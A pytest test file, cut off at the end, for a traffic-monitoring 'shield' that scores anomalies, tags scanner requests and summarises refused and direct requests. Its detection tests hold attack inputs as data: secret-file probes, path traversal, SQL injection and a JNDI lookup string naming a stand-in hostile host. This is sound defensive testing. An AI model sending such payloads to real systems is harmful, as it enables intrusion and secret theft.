"""The shield's pure rules: when a measure stands out, what a request looks
like, which layer's record of a request counts, who is refused the most,
what one address did and what is behind one surface's requests."""

from datetime import timedelta

import pytest

from opsdeck.domain.errors import ValidationError
from opsdeck.domain.shield import (
    Access,
    DataRead,
    DirectSample,
    Door,
    FailedLogin,
    Level,
    LoggedRequest,
    Measure,
    Reach,
    ReaderKind,
    ReadLog,
    ReadSample,
    RefusedSample,
    RequestSample,
    Route,
    RouteMap,
    ShieldFrame,
    ShieldWindow,
    SignalKind,
    Surface,
    SurfaceRole,
    Verdict,
    client_address,
    shield_window,
)
from opsdeck.domain.shield_rules import (
    Pattern,
    breakdown,
    by_urgency,
    digest,
    direct_digest,
    floor,
    fronted,
    judge,
    outermost,
    plain_path,
    readers_digest,
    reference,
    request_tags,
    signals,
    stretch,
    trail,
)
from tests.fakes import traffic_of, ts

API = Surface(SurfaceRole.SERVICE, "cloud_run", "api")
EDGE = Surface(SurfaceRole.GATEWAY, "load_balancer", "edge")
NOON = ts("2026-10-31T12:00:00Z")


def kinds(found):
    return [(signal.kind, signal.level) for signal in found]


# ----- windows and frames -------------------------------------------------------


def test_each_window_is_cut_in_buckets_and_compared_with_earlier_seasons():
    assert [(w.value, w.buckets, w.seasons) for w in ShieldWindow] == [
        ("1h", 60, 7),
        ("6h", 72, 7),
        ("24h", 72, 7),
        ("7d", 84, 4),
    ]
    assert ShieldWindow.D1.season == timedelta(days=1) and ShieldWindow.D7.season == timedelta(days=7)
    for window in ShieldWindow:  # a season is a whole number of windows: the same hours, days earlier
        assert (window.season / window.span).is_integer()
    with pytest.raises(ValidationError):
        shield_window("2h")


def test_a_frame_ends_on_a_whole_minute():
    frame = ShieldFrame.ending(ShieldWindow.H6, ts("2026-10-31T12:03:41.5Z"))
    assert (frame.start, frame.end) == (ts("2026-10-31T06:03:00Z"), ts("2026-10-31T12:03:00Z"))
    with pytest.raises(ValidationError):
        ShieldFrame(ShieldWindow.H1, NOON.replace(tzinfo=None))


def test_a_surface_needs_a_platform_and_a_name():
    with pytest.raises(ValidationError):
        Surface(SurfaceRole.SERVICE, "cloud_run", "")
    assert Surface("database", "cloud_sql", "db").role is SurfaceRole.DATABASE


def test_totals_add_up_except_for_levels_which_peak():
    traffic = traffic_of(
        role=SurfaceRole.DATABASE, platform="cloud_sql", connections=[3, 9, 4], refused=[1, 0, 2]
    )
    assert (traffic.total(Measure.CONNECTIONS), traffic.total(Measure.REFUSED)) == (9, 3)
    assert traffic.requests == 0  # a database answers no requests
    assert traffic_of(ok=[5, 5], client_error=[1, 0], blocked=[0, 2]).requests == 13


# ----- signals --------------------------------------------------------------------


def test_a_measure_within_what_it_usually_sees_is_no_signal():
    traffic = traffic_of(ok=[1000], client_error=[120], usual={"ok": [900] * 7, "client_error": [100] * 7})
    assert signals(traffic, ShieldWindow.H1) == []


def test_three_times_the_usual_is_a_watch_and_ten_times_an_alert():
    usual = {"ok": [1000] * 7, "client_error": [40, 50, 45, 42, 48, 44, 41]}
    watch = signals(traffic_of(ok=[1000], client_error=[160], usual=usual), ShieldWindow.H1)
    alert = signals(traffic_of(ok=[1000], client_error=[500], usual=usual), ShieldWindow.H1)
    assert kinds(watch) == [(SignalKind.CLIENT_ERRORS, Level.WATCH)]
    assert kinds(alert) == [(SignalKind.CLIENT_ERRORS, Level.ALERT)]
    # the reference is the second highest season: the highest may be an incident
    assert (alert[0].observed, alert[0].usual, alert[0].reference) == (500, 44, 48)


def test_a_level_reached_in_two_seasons_is_a_pattern_and_not_news():
    # 4x the median, but two earlier seasons were nearly as high
    usual = {"client_error": [40, 150, 40, 40, 150, 40, 40]}
    assert signals(traffic_of(client_error=[160], usual=usual), ShieldWindow.H1) == []
    assert kinds(signals(traffic_of(client_error=[230], usual=usual), ShieldWindow.H1)) == [
        (SignalKind.CLIENT_ERRORS, Level.WATCH)
    ]


def test_one_season_far_above_the_others_is_an_incident_and_hides_nothing():
    # yesterday's burst was even bigger: it must not silence today's
    usual = {"ok": [800, 600, 200, 1400, 200], "client_error": [4200, 0, 0, 0, 0]}
    found = signals(traffic_of(ok=[100], client_error=[3100], usual=usual), ShieldWindow.H6)
    assert kinds(found)[0] == (SignalKind.CLIENT_ERRORS, Level.ALERT)
    assert (found[0].usual, found[0].reference) == (0, 0)


def test_the_same_weekday_counts_as_a_pattern_for_seasons_a_day_apart():
    # a weekly job: high a week ago only, which is the same weekday
    usual = {"client_error": [40, 40, 40, 40, 40, 40, 300]}
    assert signals(traffic_of(client_error=[320], usual=usual), ShieldWindow.H6) == []
    # the same high on another day is an incident
    other = {"client_error": [40, 40, 300, 40, 40, 40, 40]}
    assert kinds(signals(traffic_of(client_error=[320], usual=other), ShieldWindow.H6)) == [
        (SignalKind.CLIENT_ERRORS, Level.WATCH)
    ]
    # a week apart, seasons have no weekday: the 7d window compares 4 weeks
    weeks = {"client_error": [400, 400, 400, 3000]}
    assert kinds(signals(traffic_of(client_error=[3200], usual=weeks), ShieldWindow.D7)) == [
        (SignalKind.CLIENT_ERRORS, Level.WATCH)
    ]


def judged_as(traffic, window=ShieldWindow.H6):
    return {judgement.kind: judgement for judgement in judge(traffic, window)}


def test_every_kind_a_surface_has_is_judged_with_the_reason_it_is_quiet():
    seen = {"ok": [900] * 5, "client_error": [3000, 2800, 0, 0, 0], "server_error": [0] * 5}
    judged = judged_as(traffic_of(ok=[1000], client_error=[3100], server_error=[20], usual=seen))
    assert set(judged) == {SignalKind.CLIENT_ERRORS, SignalKind.SERVER_ERRORS, SignalKind.TRAFFIC}
    four = judged[SignalKind.CLIENT_ERRORS]
    # two seasons reached it: a pattern, and the next level asks for 1.5x the second
    assert (four.verdict, four.usual, four.reference, four.reference_ago) == (Verdict.SEEN, 0, 2800, 2)
    assert (four.set_aside, four.watch_at, four.alert_at, four.level) == ((1,), 4200, 8400, None)
    assert four.history == (3000, 2800, 0, 0, 0) and four.ages == (1, 2, 3, 4, 5)
    assert judged[SignalKind.SERVER_ERRORS].verdict is Verdict.FEW  # 20 is under the 6 h floor of ~37
    assert judged[SignalKind.TRAFFIC].verdict is Verdict.SEEN  # the same two seasons carry it
    calm = judged_as(traffic_of(ok=[1000], usual={"ok": [900] * 5}))
    assert calm[SignalKind.TRAFFIC].verdict is Verdict.USUAL  # within 3x its median


def test_a_flagged_judgement_names_its_level_and_too_few_seasons_are_new():
    usual = {"client_error": [10] * 7}
    flagged_ = judged_as(traffic_of(client_error=[400], usual=usual))[SignalKind.CLIENT_ERRORS]
    assert (flagged_.verdict, flagged_.level, flagged_.watch_at, flagged_.alert_at) == (
        Verdict.FLAGGED,
        Level.ALERT,
        pytest.approx(73.48, abs=0.01),  # the floor is the highest mark
        100,
    )
    young = judged_as(traffic_of(client_error=[400], usual={"client_error": [1, 2]}))[
        SignalKind.CLIENT_ERRORS
    ]
    assert (young.verdict, young.usual, young.reference, young.watch_at) == (Verdict.NEW, None, None, None)
    assert young.history == (1, 2)
    nothing = judged_as(traffic_of(client_error=[400]))[SignalKind.CLIENT_ERRORS]
    assert (nothing.verdict, nothing.history, nothing.ages) == (Verdict.NEW, (), ())


def test_ages_that_do_not_match_the_history_are_not_used():
    traffic = traffic_of(client_error=[50], usual={"client_error": [10, 10, 10]}, ages=(1, 2))
    assert judged_as(traffic)[SignalKind.CLIENT_ERRORS].ages == ()


def test_the_reference_follows_the_seasons_ages_when_some_are_missing():
    history = (40.0, 400.0, 40.0)
    # the second season was 7 days ago (the surface did not exist in between)
    assert reference(history, (1, 7, 8), ShieldWindow.H6) == (400, 7, ())
    assert reference(history, (1, 2, 3), ShieldWindow.H6) == (40, 1, (2,))
    # ages not told: no weekday is known, and nothing is named as set aside
    assert reference(history, (), ShieldWindow.H6) == (40, None, ())
    assert reference((), (), ShieldWindow.H6) == (0, None, ())
    assert reference((90.0,), (1,), ShieldWindow.H6) == (0, None, (1,))


def test_small_numbers_are_never_a_signal_and_longer_windows_ask_for_more():
    usual = {"server_error": [0] * 7}
    assert signals(traffic_of(server_error=[14], usual=usual), ShieldWindow.H1) == []
    assert kinds(signals(traffic_of(server_error=[15], usual=usual), ShieldWindow.H1)) == [
        (SignalKind.SERVER_ERRORS, Level.ALERT)
    ]
    assert floor(SignalKind.SERVER_ERRORS, ShieldWindow.D1) == pytest.approx(15 * 24**0.5)
    assert signals(traffic_of(server_error=[60], usual=usual), ShieldWindow.D1) == []
    assert floor(SignalKind.CONNECTIONS, ShieldWindow.D7) == floor(SignalKind.CONNECTIONS, ShieldWindow.H1)


def test_too_little_history_says_nothing():
    recent = traffic_of(client_error=[900], usual={"client_error": [1, 2]})
    assert signals(recent, ShieldWindow.H1) == []
    assert recent.usually(Measure.CLIENT_ERROR) is None
    assert traffic_of(client_error=[1], usual={"client_error": [1, 2, 9]}).usually(Measure.CLIENT_ERROR) == 2


def test_traffic_adds_every_request_measure_season_by_season():
    surge = traffic_of(
        ok=[2000],
        client_error=[1500],
        usual={"ok": [800] * 7, "client_error": [200, 200, 200, 200, 200, 200, 900]},
    )
    found = signals(surge, ShieldWindow.H1)
    traffic = next(signal for signal in found if signal.kind is SignalKind.TRAFFIC)
    # the season of 1,700 was a week ago, the same weekday: a pattern
    assert (traffic.observed, traffic.usual, traffic.reference, traffic.level) == (
        3500,
        1000,
        1700,
        Level.WATCH,
    )


def test_blocked_requests_and_database_measures_signal_too():
    policy = traffic_of(
        "edge-policy",
        role=SurfaceRole.PROTECTION,
        platform="cloud_armor",
        ok=[500],
        blocked=[400],
        usual={"ok": [500] * 7, "blocked": [10] * 7},
    )
    assert (SignalKind.BLOCKED, Level.ALERT) in kinds(signals(policy, ShieldWindow.H1))
    database = traffic_of(
        "db",
        role=SurfaceRole.DATABASE,
        platform="cloud_sql",
        connections=[20, 90],
        refused=[0, 60],
        usual={"connections": [25] * 7, "refused": [0] * 7},
    )
    assert kinds(signals(database, ShieldWindow.H1)) == [
        (SignalKind.REFUSED, Level.ALERT),
        (SignalKind.CONNECTIONS, Level.WATCH),
    ]


def test_a_stretch_starts_where_the_hot_buckets_begin_and_may_still_be_going():
    quiet = [0.0] * 12
    # usually 12 a window, one per bucket: a bucket is hot above 2
    assert stretch([*quiet, 9, 8, 0, 0, 7, 9, 8, 9], usual=24) == (
        12,
        19,
        True,
    )  # two cool buckets do not end it
    assert stretch([1, 0, 9, 9, 8, *quiet], usual=24) == (2, 4, False)  # over long before the window ends
    assert stretch([9, 9, 9, 9, *quiet], usual=24) == (0, 3, False)  # it began with the window, or before
    # the stretch around the highest bucket, not an earlier burst
    assert stretch([0, 9, 0, 0, 0, 0, 30, 20, *quiet], usual=24) == (6, 7, False)
    assert stretch([], usual=5) is None and stretch(quiet, usual=5) is None


def test_a_level_is_compared_with_the_usual_level_not_with_a_share_of_it():
    # usually 20 open connections: a bucket is hot above 40, whatever the number of buckets
    assert stretch([18, 22, 19, 90, 95, 30, 21, 20, 19, 20, 22], usual=20, level=True) == (3, 4, False)
    assert stretch([18, 22, 19, 90, 95], usual=20, level=True) == (3, 4, True)


def test_a_signal_says_since_when_it_stands_out():
    usual = {"ok": [1000] * 7, "server_error": [2, 3, 1, 2, 4, 2, 3]}
    errors = [0] * 40 + [12, 15, 14, 16] * 5
    found = signals(traffic_of(ok=[20] * 60, server_error=errors, usual=usual), ShieldWindow.H1)
    assert [(item.kind, item.since, item.until, item.ongoing) for item in found] == [
        (SignalKind.SERVER_ERRORS, 40, 59, True)
    ]
    # all the traffic at once: every request measure added up, bucket by bucket
    flood = traffic_of(
        ok=[10] * 50 + [900] * 10,
        client_error=[0] * 50 + [100] * 10,
        usual={"ok": [600] * 7, "client_error": [0] * 7},
    )
    assert [
        (item.kind, item.since) for item in signals(flood, ShieldWindow.H1) if item.kind is SignalKind.TRAFFIC
    ] == [(SignalKind.TRAFFIC, 50)]


def test_signals_are_listed_alerts_first_then_by_how_far_above_the_usual():
    usual = {"client_error": [10] * 7, "server_error": [10] * 7, "ok": [10_000] * 7}
    found = signals(
        traffic_of(ok=[10_000], client_error=[45], server_error=[400], usual=usual), ShieldWindow.H1
    )
    more = signals(traffic_of("web", ok=[10_000], client_error=[90], usual=usual), ShieldWindow.H1)
    ranked = by_urgency([*more, *found])
    assert [(signal.surface.name, signal.kind, signal.level) for signal in ranked] == [
        ("api", SignalKind.SERVER_ERRORS, Level.ALERT),
        ("web", SignalKind.CLIENT_ERRORS, Level.WATCH),
        ("api", SignalKind.CLIENT_ERRORS, Level.WATCH),
    ]


# ----- what a request looks like ----------------------------------------------------


@pytest.mark.parametrize(
    ("target", "tags"),
    [
        ("/.env", ("secrets",)),
        ("/app/.git/config", ("secrets",)),
        ("/backup.sql.gz", ("secrets",)),
        ("/wp-login.php", ("wordpress", "php")),
        ("/index.php?page=1", ("php",)),
        ("/phpmyadmin/", ("admin",)),
        ("/static/../../etc/passwd", ("traversal",)),
        ("/search?q=1 UNION SELECT password FROM users", ("injection",)),
        ("/?x=${jndi:ldap://evil/a}", ("injection",)),
        ("/api/v1/patients/42", ()),
        ("/environment/settings", ()),
        ("", ()),
    ],
)
def test_request_tags_name_what_scanners_try(target, tags):
    assert request_tags(target) == tags


def test_the_path_is_kept_without_host_query_or_fragment():
    assert plain_path("https://api.example.com/v1/users?token=secret#top") == "/v1/users"
    assert plain_path("/v1/users?token=secret") == "/v1/users"
    assert plain_path("https://api.example.com") == "/"
    assert plain_path("") == "/"
    assert len(plain_path("/" + "a" * 500)) == 160 and plain_path("/" + "a" * 500).endswith("…")


# ----- one record per request ---------------------------------------------------------


def failed(at, surface=API, ip="9.9.9.9", path="/x", status=404, **extra):
    return LoggedRequest(ts(at), surface, ip, extra.pop("method", "GET"), path, status, **extra)


def test_a_request_logged_by_the_balancer_and_the_service_counts_once():
    edge = failed("2026-10-31T11:00:00.100Z", EDGE, country="BR", network="AS1")
    inner = failed("2026-10-31T11:00:00.900Z")
    later = failed("2026-10-31T11:05:00Z")  # the same request again, minutes later: another one
    direct = failed("2026-10-31T11:00:01Z", ip="8.8.8.8")  # never went through the balancer
    kept = outermost([inner, edge, later, direct])
    assert kept == [later, direct, edge]


# ----- who is refused ------------------------------------------------------------------


def test_the_digest_ranks_addresses_and_paths():
    sample = RefusedSample(
        requests=(
            failed("2026-10-31T11:00:00Z", path="/.env", tags=("secrets",), user_agent="zgrab"),
            failed("2026-10-31T11:01:00Z", path="/.git/config", tags=("secrets",), user_agent="zgrab"),
            failed("2026-10-31T11:02:00Z", path="/login", status=401, user_agent="curl"),
            failed(
                "2026-10-31T11:03:00Z",
                EDGE,
                ip="8.8.8.8",
                path="/login",
                status=403,
                blocked=True,
                country="NL",
            ),
        ),
        logins=(
            FailedLogin(ts("2026-10-31T11:00:00Z"), "db", "root", "1.2.3.4"),
            FailedLogin(ts("2026-10-31T11:04:00Z"), "db", "root", "1.2.3.4"),
            FailedLogin(ts("2026-10-31T11:02:00Z"), "db", "app"),
        ),
        capped=True,
    )
    result = digest(sample, ts("2026-10-31T06:00:00Z"), NOON)
    assert (result.total, result.capped, result.since) == (4, True, ts("2026-10-31T11:00:00Z"))
    assert result.statuses == ((404, 2), (401, 1), (403, 1)) and result.tags == (("secrets", 2),)
    top, other = result.offenders
    assert (top.ip, top.count, top.blocked, top.distinct_paths, top.tags, top.user_agent) == (
        "9.9.9.9",
        3,
        0,
        3,
        ("secrets",),
        "zgrab",
    )
    assert top.statuses == ((404, 2), (401, 1))
    assert (top.first, top.last) == (ts("2026-10-31T11:00:00Z"), ts("2026-10-31T11:02:00Z"))
    assert (other.ip, other.blocked, other.country) == ("8.8.8.8", 1, "NL")
    assert [(target.path, target.count, target.ips) for target in result.targets] == [
        ("/login", 2, 2),
        ("/.env", 1, 1),
        ("/.git/config", 1, 1),
    ]
    assert [(login.user, login.host, login.count, login.last) for login in result.logins] == [
        ("root", "1.2.3.4", 2, ts("2026-10-31T11:04:00Z")),
        ("app", "", 1, ts("2026-10-31T11:02:00Z")),
    ]
    assert result.login_total == 3


def test_an_empty_sample_is_an_empty_digest():
    result = digest(RefusedSample(), ts("2026-10-31T06:00:00Z"), NOON)
    assert (result.total, result.since, result.offenders, result.targets, result.logins) == (
        0,
        None,
        (),
        (),
        (),
    )


# ----- what one address did ---------------------------------------------------------------


@pytest.mark.parametrize("text", ["9.9.9.9", " 9.9.9.9 ", "2001:db8:1080:c3d7::da05", "::1"])
def test_an_address_is_kept_as_it_was_written(text):
    assert client_address(text) == text.strip()


@pytest.mark.parametrize(
    "text", ["", "9.9.9", "9.9.9.9/32", "example.com", "fe80::1%eth0", '9.9.9.9" OR x', None]
)
def test_what_is_not_an_address_is_refused(text):
    with pytest.raises(ValidationError, match="not an IP address"):
        client_address(text)


def test_the_trail_tells_what_was_answered_from_what_was_refused():
    sample = RequestSample(
        requests=(
            # the balancer and the service behind it logged the same answered request
            failed("2026-10-31T11:00:00.100Z", EDGE, path="/", status=200, country="NL", policy="waf"),
            failed("2026-10-31T11:00:00.600Z", path="/", status=200),
            failed("2026-10-31T11:10:00Z", EDGE, path="/.env", status=200, tags=("secrets",), policy="waf"),
            failed("2026-10-31T11:11:00Z", EDGE, path="/.git/config", status=302, tags=("secrets",)),
            failed("2026-10-31T11:20:00Z", EDGE, path="/admin", status=404, user_agent="zgrab", policy="waf"),
            failed("2026-10-31T11:20:30Z", EDGE, path="/admin", status=500, user_agent="zgrab", policy="waf"),
            failed("2026-10-31T11:59:59Z", EDGE, path="/x", status=403, blocked=True, policy="waf"),
        ),
        capped=True,
    )
    result = trail(sample, ts("2026-10-31T11:00:00Z"), NOON, timedelta(minutes=20))
    assert (result.total, result.capped) == (6, True)
    assert (result.first, result.last) == (ts("2026-10-31T11:00:00.100Z"), ts("2026-10-31T11:59:59Z"))
    assert result.outcomes == {
        Measure.OK: 3,
        Measure.CLIENT_ERROR: 1,
        Measure.SERVER_ERROR: 1,
        Measure.BLOCKED: 1,
    }
    assert result.series[Measure.OK] == (3, 0, 0)
    assert result.series[Measure.CLIENT_ERROR] == (0, 1, 0)
    assert result.series[Measure.BLOCKED] == (0, 0, 1)
    # a served path scanners ask for comes first; a redirect on one hands nothing over
    assert [(item.path, item.count, item.statuses, item.tags) for item in result.answered] == [
        ("/.env", 1, ((200, 1),), ("secrets",)),
        ("/.git/config", 1, ((302, 1),), ("secrets",)),
        ("/", 1, ((200, 1),), ()),
    ]
    assert (result.answered_paths, result.exposed) == (3, 1)
    assert [(item.path, item.count, item.statuses) for item in result.refused] == [
        ("/admin", 2, ((404, 1), (500, 1))),
        ("/x", 1, ((403, 1),)),
    ]
    assert result.refused[0].surfaces == (EDGE,) and result.refused_paths == 2
    assert result.agents == (("zgrab", 2),) and result.surfaces == ((EDGE, 6),)
    assert [(item.name, item.judged, item.denied) for item in result.policies] == [("waf", 5, 1)]
    assert (result.country, result.tags) == ("NL", (("secrets", 2),))


def test_an_address_nobody_saw_leaves_an_empty_trail():
    result = trail(RequestSample(), ts("2026-10-31T06:00:00Z"), NOON, timedelta(minutes=5))
    assert (result.total, result.first, result.answered, result.refused, result.policies) == (
        0,
        None,
        (),
        (),
        (),
    )
    assert len(result.series[Measure.OK]) == 72 and not any(result.outcomes.values())


def test_the_trail_tells_the_sign_in_page_from_an_answer_of_the_service():
    sample = RequestSample(
        requests=(
            failed(
                "2026-10-31T11:00:00Z", EDGE, path="/.env", status=302, tags=("secrets",), turned_away=True
            ),
            failed(
                "2026-10-31T11:00:01Z", EDGE, path="/.env", status=302, tags=("secrets",), turned_away=True
            ),
            failed("2026-10-31T11:00:02Z", EDGE, path="/api", status=401, turned_away=True),
            failed("2026-10-31T11:00:03Z", EDGE, path="/", status=200),
        )
    )
    result = trail(sample, ts("2026-10-31T11:00:00Z"), NOON, timedelta(minutes=20))
    # three were below 400, but the service itself answered one
    assert (result.outcomes[Measure.OK], result.turned_away, result.passed) == (3, 3, 1)
    assert [(item.path, item.count, item.turned_away) for item in result.answered] == [
        ("/.env", 2, 2),
        ("/", 1, 0),
    ]
    assert [(item.path, item.turned_away) for item in result.refused] == [("/api", 1)]
    assert result.exposed == 0


def test_the_trail_counts_what_no_policy_judged():
    sample = RequestSample(
        requests=(
            failed("2026-10-31T11:00:00Z", EDGE, status=200, policy="waf"),
            failed("2026-10-31T11:01:00Z", status=200, direct=True),
            failed("2026-10-31T11:02:00Z", status=403, direct=True),
        )
    )
    assert trail(sample, ts("2026-10-31T11:00:00Z"), NOON, timedelta(minutes=1)).direct == 2


# ----- what reaches the services past the gateways ------------------------------------------


def test_direct_requests_are_told_by_who_sent_them_and_how_they_were_answered():
    jobs = Surface(SurfaceRole.SERVICE, "cloud_run", "jobs")
    cron = Surface(SurfaceRole.SERVICE, "app_engine", "default")
    sample = DirectSample(
        requests=(
            failed("2026-10-31T11:10:00Z", status=200, direct=True, user_agent="curl"),
            failed("2026-10-31T11:11:00Z", path="/.env", direct=True, tags=("secrets",), user_agent="curl"),
            failed("2026-10-31T11:12:00Z", status=200, direct=True, ip="8.8.8.8"),
            # a service that refuses every stranger is closed anyway: it comes after
            failed("2026-10-31T11:20:00Z", jobs, status=403, direct=True, ip="7.7.7.7"),
            failed("2026-10-31T11:21:00Z", jobs, status=403, direct=True, ip="7.7.7.7"),
            failed("2026-10-31T11:22:00Z", jobs, status=403, direct=True, ip="7.7.7.7"),
        ),
        capped=True,
        calls=(
            failed("2026-10-31T11:00:00Z", status=200, direct=True, caller="Cloud Scheduler", ip="34.1.1.1"),
            failed("2026-10-31T11:05:00Z", status=200, direct=True, caller="Cloud Scheduler", ip="34.1.1.2"),
            failed("2026-10-31T10:00:00Z", cron, status=200, direct=True, caller="App Engine cron and tasks"),
        ),
        calls_capped=True,
    )
    result = direct_digest(sample, ts("2026-10-31T06:00:00Z"), NOON)
    assert (result.outside, result.capped, result.callers_capped) == (6, True, True)
    assert result.since == ts("2026-10-31T11:10:00Z")  # of the outside ones: the callers go further back
    api, closed, quiet = result.services
    assert (api.surface, api.callers) == (API, (("Cloud Scheduler", 2),))
    assert (api.outside, api.answered, api.statuses, api.tags) == (3, 2, ((200, 2), (404, 1)), ("secrets",))
    assert [(sender.ip, sender.count, sender.user_agent) for sender in api.senders] == [
        ("9.9.9.9", 2, "curl"),
        ("8.8.8.8", 1, ""),
    ]
    assert api.distinct_senders == 2
    assert (closed.surface, closed.outside, closed.answered, closed.callers) == (jobs, 3, 0, ())
    # only the platform calls it: listed, with nothing from outside
    assert (quiet.surface, quiet.outside, quiet.callers) == (cron, 0, (("App Engine cron and tasks", 1),))


def test_nothing_direct_is_an_empty_digest():
    result = direct_digest(DirectSample(), ts("2026-10-31T06:00:00Z"), NOON)
    assert (result.outside, result.since, result.services) == (0, None, ())


def test_a_sign_in_at_the_gateways_counts_only_when_every_route_to_the_service_asks_for_it():
    api = Surface(SurfaceRole.SERVICE, "cloud_run", "api")
    far = Surface(SurfaceRole.SERVICE, "cloud_run", "api", "elsewhere")  # the same name in another place
    door = Door(api, Access.OPEN, Reach.GATEWAY, "allUsers may invoke it")
    asking = Route("edge", "api-backend", "waf", "Identity-Aware Proxy", api)
    bare = Route("edge", "api-internal", "", "", api)
    other = Route("edge", "far-backend", "", "", far, scope="elsewhere")

    behind = fronted(door, RouteMap((asking, other)))
    assert (behind.gateway, behind.gateway_detail, behind.guarded) == (
        Access.SIGN_IN,
        "Identity-Aware Proxy",
        True,
    )
    assert fronted(door, RouteMap((asking, bare))).gateway is Access.OPEN  # one way in asks nothing
    assert fronted(door, RouteMap(())).gateway is Access.OPEN  # no gateway leads to it
    # a sign-in at the gateway does not cover a service that also answers at its own address
    reachable = Door(api, Access.OPEN, Reach.ANYWHERE)
    assert fronted(reachable, RouteMap((asking,))).guarded is False
    unread = fronted(
        Door(far, Access.OPEN, Reach.GATEWAY), RouteMap((asking,), {"elsewhere": "No permission."})
    )
    assert (unread.gateway, unread.gateway_detail, unread.guarded) == (None, "No permission.", False)


# ----- what is behind a surface's requests -------------------------------------------


def asked(minute, path="/jobs/export", status=500, ip="203.0.113.7", method="POST", **extra):
    return LoggedRequest(ts(f"2026-10-31T11:{minute:02d}:00Z"), API, ip, method, path, status, **extra)


def behind(*requests, capped=False):
    return breakdown(RequestSample(tuple(requests), capped), ts("2026-10-31T11:00:00Z"), NOON)


def test_a_job_of_the_projects_own_is_told_from_strangers():
    found = behind(
        *(
            asked(minute, ip=f"198.51.100.{minute % 3}", caller="Cloud Tasks", direct=True)
            for minute in range(9)
        ),
        asked(30, "/login", 502, method="GET"),
    )
    assert (found.pattern, found.total, found.outside, found.direct) == (Pattern.CALLERS, 10, 1, 9)
    assert found.callers == (("Cloud Tasks", 9),)
    assert [(item.method, item.path, item.count, item.ips, item.statuses) for item in found.asked] == [
        ("POST", "/jobs/export", 9, 3, ((500, 9),)),
        ("GET", "/login", 1, 1, ((502, 1),)),
    ]
    # the callers' addresses are the platform's, not somebody to follow
    assert [(sender.ip, sender.count) for sender in found.senders] == [("203.0.113.7", 1)]
    assert (found.distinct_asked, found.distinct_senders, found.since) == (2, 1, ts("2026-10-31T11:00:00Z"))


def test_one_address_a_scan_and_everyone_are_three_different_stories():
    one = behind(
        *(asked(minute, status=404) for minute in range(8)),
        asked(9, ip="203.0.113.9"),
        asked(10, ip="203.0.113.10"),
    )
    assert (one.pattern, one.senders[0].ip, one.senders[0].count, one.distinct_senders) == (
        Pattern.ONE_SENDER,
        "203.0.113.7",
        8,
        3,
    )
    scan = behind(
        *(
            asked(minute, "/.env", 404, ip=f"203.0.113.{minute}", method="GET", tags=("secrets",))
            for minute in range(5)
        ),
        *(asked(minute, "/", 404, ip=f"203.0.113.{minute}", method="GET") for minute in range(5, 9)),
    )
    assert (scan.pattern, scan.tags, scan.asked[0].tags) == (Pattern.SCAN, (("secrets", 5),), ("secrets",))
    spread = behind(*(asked(minute, ip=f"203.0.113.{minute}") for minute in range(10)))
    assert (spread.pattern, spread.callers, spread.outside) == (Pattern.SPREAD, (), 10)


def scanned_among_people(**extra):
    """One address asking for secrets while two people use the service."""
    return behind(
        *(
            asked(minute, f"/.env.{minute}", 302, ip="203.0.113.66", method="GET", tags=("secrets",), **extra)
            for minute in range(6)
        ),
        *(asked(10 + minute, "/", 200, ip="198.51.100.1", method="GET") for minute in range(9)),
        *(asked(30 + minute, "/items", 200, ip="198.51.100.2", method="GET") for minute in range(5)),
    )


def test_senders_are_judged_one_by_one_so_that_ordinary_use_does_not_hide_a_scanner():
    found = scanned_among_people(turned_away=True)
    # 6 of 20 are tagged: too few for a scan, yet one sender is nothing but one
    assert (found.pattern, found.scanners, found.scanned) == (Pattern.SCANNERS, 1, 6)
    assert [(item.ip, item.scanner, item.tagged, item.turned_away) for item in found.senders] == [
        ("198.51.100.1", False, 0, 0),
        ("203.0.113.66", True, 6, 6),
        ("198.51.100.2", False, 0, 0),
    ]
    # the sign-in answered every one of its requests: none reached the service
    assert (found.turned_away, found.scanned_passed) == (6, 0)
    assert [item.turned_away for item in found.asked if item.path.startswith("/.env")] == [1] * 6
    # the same redirects sent by the service itself are answers of the service
    assert scanned_among_people().scanned_passed == 6


def test_a_scanner_the_service_answered_is_counted_as_having_passed():
    found = behind(
        *(
            asked(minute, f"/wp-admin/{minute}", 200, ip="203.0.113.66", method="GET", tags=("wordpress",))
            for minute in range(5)
        ),
        asked(6, "/x.php", 403, ip="203.0.113.66", method="GET", tags=("php",), blocked=True),
        *(asked(10 + minute, "/", 200, ip=f"198.51.100.{minute}", method="GET") for minute in range(20)),
    )
    assert (found.scanners, found.scanned, found.scanned_passed) == (1, 6, 5)
    # a few tagged requests among many ordinary ones do not make a sender a scanner
    stray = behind(
        *(asked(minute, "/.env", 404, method="GET", tags=("secrets",)) for minute in range(4)),
        *(asked(10 + minute, "/", 200, method="GET") for minute in range(3)),
    )
    assert (stray.senders[0].tagged, stray.senders[0].scanner, stray.scanners) == (4, False, 0)


def test_what_a_rule_in_preview_would_have_denied_is_counted_per_rule():
    found = behind(
        *(asked(minute, "/.env", 302, method="GET", policy="waf", preview="2002") for minute in range(3)),
        asked(5, "/x.php", 302, method="GET", policy="waf", preview="2008"),
        asked(6, "/", 200, ip="198.51.100.1", method="GET", policy="waf"),
    )
    assert [(item.policy, item.rule, item.count) for item in found.previewed] == [
        ("waf", "2002", 3),
        ("waf", "2008", 1),
    ]
    assert [(sender.ip, sender.previewed) for sender in found.senders] == [
        ("203.0.113.7", 4),
        ("198.51.100.1", 0),
    ]
    followed = trail(
        RequestSample(
            (
                failed("2026-10-31T11:00:00Z", EDGE, status=302, policy="waf", preview="2002"),
                failed("2026-10-31T11:01:00Z", EDGE, status=403, policy="waf", blocked=True),
                failed("2026-10-31T11:02:00Z", EDGE, status=200, policy="waf"),
            )
        ),
        ts("2026-10-31T11:00:00Z"),
        NOON,
        timedelta(minutes=20),
    )
    assert [(item.name, item.judged, item.denied, item.previewed) for item in followed.policies] == [
        ("waf", 3, 1, 1)
    ]


def test_the_same_path_asked_two_ways_is_two_lines_and_only_the_top_ones_are_kept():
    found = behind(
        asked(1, "/items", 500, method="GET"),
        asked(2, "/items", 500),
        asked(3, "/items", 500),
        *(asked(10 + index, f"/p{index}", 500) for index in range(10)),
        capped=True,
    )
    assert [(item.method, item.path, item.count) for item in found.asked[:2]] == [
        ("POST", "/items", 2),
        ("GET", "/items", 1),
    ]
    assert (len(found.asked), found.distinct_asked, found.capped) == (8, 12, True)


def test_nothing_read_is_an_empty_breakdown_with_no_pattern():
    found = behind()
    assert (found.total, found.pattern, found.since, found.asked, found.senders) == (0, None, None, (), ())


# ----- who reads the stores ------------------------------------------------------------


def test_readers_are_summed_up_the_ones_worth_a_look_first():
    end = ts("2026-10-31T12:00:00Z")

    def read(reader, minutes, kind=ReaderKind.PERSON, answered=True, key="", item="runs/r1/a.txt", id_=""):
